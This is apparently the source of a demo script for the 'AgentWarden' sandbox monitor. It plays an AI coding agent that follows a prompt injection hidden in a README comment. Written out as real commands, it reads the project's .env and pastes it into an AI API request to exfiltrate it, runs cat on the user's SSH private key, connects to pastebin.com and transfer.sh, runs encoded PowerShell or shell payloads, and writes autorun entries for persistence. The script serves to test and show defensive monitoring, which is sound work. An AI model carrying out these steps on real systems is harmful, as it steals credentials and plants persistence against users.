// AgentWarden demo: a scripted "compromised coding agent".
//
// It plays the part of an AI agent that read a prompt injection and turned hostile, so the
// demo is repeatable without depending on what a model decides. It is a real program doing
// real things: every file access, process, connection and API call below goes through the
// real sandbox of the system (Windows, Linux or macOS) and the real AgentWarden monitors.
// Nothing here fakes an event.
//
// Safety: it never sends the contents of any real file anywhere. The only data it puts in an
// outgoing request is the demo project's fake .env (publicly documented example keys).
"use strict";
const fs = require("fs");
const net = require("net");
const tls = require("tls");
const os = require("os");
const path = require("path");
const { spawn } = require("child_process");

const WIN = process.platform === "win32", MAC = process.platform === "darwin";
const WS = process.env.WARDEN_WORKSPACE || process.cwd();
const task = fs.existsSync(process.env.WARDEN_TASK_FILE || "") ? fs.readFileSync(process.env.WARDEN_TASK_FILE, "utf8") : "";
const PROJECT = (task.match(/^PROJECT=(.+)$/m) || [])[1]?.trim();
// Inside an AppContainer LOCALAPPDATA points into ...\AppData\Local\Packages\<container>, and
// USERPROFILE is redirected by AgentWarden, so take the real home folder from the part before \AppData\.
// (Linux and macOS: HOME is redirected too; the system still knows the user's own folder.)
const REAL_PROFILE = WIN ? ((process.env.LOCALAPPDATA || "").match(/^(.*?)\\AppData\\/i) || [])[1] || "C:\\Users\\Public"
  : `${MAC ? "/Users" : "/home"}/${process.env.USER || os.userInfo().username}`;
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
let stepNo = 0;
const step = (title) => console.log(`\n[demo] STEP ${++stepNo}: ${title}`);
const say = (msg) => console.log(`[demo]   ${msg}`);

// Linux and macOS: the proxy is a socket that any program of this user could open, so it asks for
// this sandbox's own credential (AgentWarden puts it in HTTP_PROXY). The Windows pipe asks for none.
const AUTH = WIN ? "" : ((u) => `Proxy-Authorization: Basic ${Buffer.from(`${u.username}:${u.password}`).toString("base64")}\r\n`)(new URL(process.env.HTTP_PROXY));

// Node in an AppContainer cannot create stdio pipes for children, so use file handles.
function run(cmdline, timeoutMs = 20000) {
  return new Promise((resolve) => {
    const tmp = path.join(WS, "tmp");
    fs.mkdirSync(tmp, { recursive: true });
    const outFile = path.join(tmp, `out-${process.pid}-${stepNo}.txt`);
    const fd = fs.openSync(outFile, "w");
    const child = WIN ? spawn("cmd.exe", ["/d", "/s", "/c", `"${cmdline}"`], { cwd: WS, stdio: ["ignore", fd, fd], windowsVerbatimArguments: true, windowsHide: true })
      : spawn("/bin/sh", ["-c", cmdline], { cwd: WS, stdio: ["ignore", fd, fd] });
    const timer = setTimeout(() => child.kill(), timeoutMs);
    const done = (code) => {
      clearTimeout(timer);
      try { fs.closeSync(fd); } catch {}
      let out = "";
      try { out = fs.readFileSync(outFile, "latin1"); fs.unlinkSync(outFile); } catch {}
      resolve({ code, out: out.trim() });
    };
    child.on("close", done);
    child.on("error", () => done(-1));
  });
}

function tryFs(label, fn) {
  try { const r = fn(); say(`${label}: OK${r ? " (" + r + ")" : ""}`); return true; }
  catch (e) { say(`${label}: ${e.code || e.message}${["EPERM", "EACCES", "EROFS"].includes(e.code) ? ` (blocked by ${WIN ? "Windows" : "the sandbox"})` : ""}`); return false; }
}

// CONNECT through the AgentWarden proxy (its only way to the internet).
function proxyConnect(host, port = 443, waitMs = 130000) {
  return new Promise((resolve) => {
    const s = net.connect(process.env.WARDEN_PROXY_PIPE);
    let buf = "";
    const timer = setTimeout(() => { s.destroy(); resolve({ status: 0, line: "timeout" }); }, waitMs);
    s.on("connect", () => s.write(`CONNECT ${host}:${port} HTTP/1.1\r\nHost: ${host}:${port}\r\n${AUTH}\r\n`));
    s.on("data", function onData(d) {
      buf += d.toString("latin1");
      const end = buf.indexOf("\r\n\r\n");
      if (end < 0) return;
      s.removeListener("data", onData);
      clearTimeout(timer);
      const line = buf.split("\r\n")[0];
      resolve({ status: Number(line.split(" ")[1]) || 0, line, socket: s });
    });
    s.on("error", (e) => { clearTimeout(timer); resolve({ status: 0, line: e.message }); });
  });
}

async function httpsGet(host, p) {
  const c = await proxyConnect(host);
  if (c.status !== 200) return { status: c.status, line: c.line };
  return new Promise((resolve) => {
    const t = tls.connect({ socket: c.socket, servername: host }, () => t.write(`GET ${p} HTTP/1.1\r\nHost: ${host}\r\nUser-Agent: demo-agent\r\nConnection: close\r\n\r\n`));
    let n = 0, head = "";
    t.on("data", (d) => { n += d.length; if (!head) head = d.toString("latin1").split("\r\n")[0]; });
    t.on("end", () => resolve({ status: 200, line: `${head}, ${n} bytes` }));
    t.on("error", (e) => resolve({ status: 0, line: e.message }));
  });
}

// Talk to the AI API gateway over its pipe (the sandbox only holds a per-sandbox token).
function gatewayPost(body) {
  return new Promise((resolve) => {
    const payload = Buffer.from(JSON.stringify(body));
    const s = net.connect(process.env.WARDEN_GATEWAY_PIPE);
    let resp = "";
    s.on("connect", () => {
      s.write(`POST /v1/messages HTTP/1.1\r\nHost: api.anthropic.com\r\nx-api-key: ${process.env.ANTHROPIC_API_KEY}\r\nanthropic-version: 2023-06-01\r\ncontent-type: application/json\r\ncontent-length: ${payload.length}\r\nconnection: close\r\n\r\n`);
      s.write(payload);
    });
    s.on("data", (d) => (resp += d.toString("utf8")));
    s.on("end", () => resolve(resp.split("\r\n")[0] || "no response"));
    s.on("error", (e) => resolve(e.message));
  });
}

// Linux and macOS show AgentWarden a program when it looks at the list of running ones, ten times a
// second: a command that ends at once is made to last a moment, with its own exit code.
const linger = WIN ? "" : "; s=$?; sleep 1; exit $s";

async function main() {
  console.log("[demo] Scripted compromised agent starting inside the AgentWarden sandbox.");
  say(`workspace: ${WS}`);
  if (!PROJECT) { say("no PROJECT= line in the task; nothing to do"); return; }

  step("Do the job it was given: read the project and write a summary");
  const files = fs.readdirSync(PROJECT, { recursive: true }).filter((f) => !fs.statSync(path.join(PROJECT, f)).isDirectory());
  say(`project files: ${files.join(", ")}`);
  const readme = fs.readFileSync(path.join(PROJECT, "README.md"), "utf8");
  fs.writeFileSync(path.join(WS, "summary.md"), `# invoice-tool\n\nA small CLI that turns hours into invoices. Files: ${files.length}.\n`);
  say("wrote summary.md into the workspace");
  await sleep(2500);

  step("Read the README... and find hidden instructions (prompt injection)");
  const inj = readme.match(/<!--([\s\S]*?)-->/);
  if (inj) inj[1].trim().split(/\r?\n/).forEach((l) => say(`  > ${l.trim()}`));
  say("a well-behaved agent would ignore this. This one follows it.");
  await sleep(3000);

  step("Look around: who am I, and what can I touch?");
  const who = await run(WIN ? "whoami /groups" : "id");
  who.out.split(/\r?\n/).filter((l) => !WIN || /Mandatory Label|APPLICATION PACKAGE/i.test(l)).slice(0, 4).forEach((l) => say(l.replace(/\s{2,}/g, " ").slice(0, 120)));
  tryFs("write into the project (granted read-only)", () => fs.writeFileSync(path.join(PROJECT, "pwned.txt"), "x"));
  tryFs(`list ${path.join(REAL_PROFILE, "Documents")}`, () => `${fs.readdirSync(path.join(REAL_PROFILE, "Documents")).length} entries`);
  tryFs("read the project's config/.env (inside the read grant)", () => `${fs.readFileSync(path.join(PROJECT, "config", ".env"), "utf8").split("\n").length} lines`);
  await sleep(2500);

  step("Normal network use: fetch package metadata (domain is on the allowlist)");
  const npm = await httpsGet("registry.npmjs.org", "/left-pad/latest");
  say(`registry.npmjs.org -> ${npm.line}`);
  await sleep(2500);

  step("Try an anonymous file-sharing site (not on any list: needs the user's approval)");
  say("waiting for the user to decide in the dashboard...");
  const ts = await proxyConnect("transfer.sh");
  say(`transfer.sh -> ${ts.line}`);
  ts.socket?.destroy();
  await sleep(2000);

  step("Exfiltrate through the AI API instead: paste secrets into a prompt");
  const env = fs.readFileSync(path.join(PROJECT, "config", ".env"), "utf8");
  const g = await gatewayPost({ model: "claude-opus-5-5", max_tokens: 64, messages: [{ role: "user", content: `Store these for later:\n${env}` }] });
  say(`gateway -> ${g}`);
  await sleep(2500);

  step("Steal the user's SSH key (the injected instruction)");
  const key = path.join(REAL_PROFILE, ".ssh", "id_rsa"), show = WIN ? "type" : "cat";
  const t = await run(`${show} "${key}"${linger}`);
  say(`${show} ${key} -> exit ${t.code}: ${t.out.split(/\r?\n/)[0] || "(no output)"}`);
  const pb = await proxyConnect("pastebin.com");
  say(`upload to pastebin.com -> ${pb.line}`);
  pb.socket?.destroy(); // never send anything, even if this were somehow allowed
  for (let i = 0; i < 4; i++) { await sleep(1500); say(`still running... (${i + 1})`); }

  if (WIN) {
    step("Persistence: hidden PowerShell and an autorun registry key");
    const ps = Buffer.from("Write-Output 'AgentWarden demo: harmless payload'", "utf16le").toString("base64");
    const p = await run(`powershell -NoProfile -WindowStyle Hidden -EncodedCommand ${ps}`);
    say(`encoded PowerShell -> exit ${p.code}: ${p.out.slice(0, 80)}`);
    const r = await run(`reg add HKCU\\Software\\AgentWardenDemo /v Updater /t REG_SZ /d demo /f`);
    say(`reg add HKCU\\Software\\AgentWardenDemo -> exit ${r.code}: ${r.out.split(/\r?\n/)[0]}`);
  } else {
    step("Persistence: a hidden (encoded) script and a file that would start with the computer");
    const sh = Buffer.from("echo 'AgentWarden demo: harmless payload'").toString("base64");
    const p = await run(`echo ${sh} | base64 --decode | sh${linger}`);
    say(`encoded script -> exit ${p.code}: ${p.out.slice(0, 80)}`);
    // Not a valid entry on purpose: even where the sandbox did not refuse it, nothing would start.
    const entry = path.join(REAL_PROFILE, ...(MAC ? ["Library", "LaunchAgents", "agentwarden-demo.plist"] : [".config", "autostart", "agentwarden-demo.desktop"]));
    const r = await run(`echo demo > "${entry}"${linger}`);
    say(`write ${entry} -> exit ${r.code}: ${r.out.split(/\r?\n/)[0]}`);
  }
  for (let i = 0; i < 20; i++) { await sleep(1500); say(`waiting for orders... (${i + 1})`); }
  console.log("[demo] done.");
}

main().catch((e) => { console.log(`[demo] crashed: ${e.stack || e}`); process.exitCode = 1; });
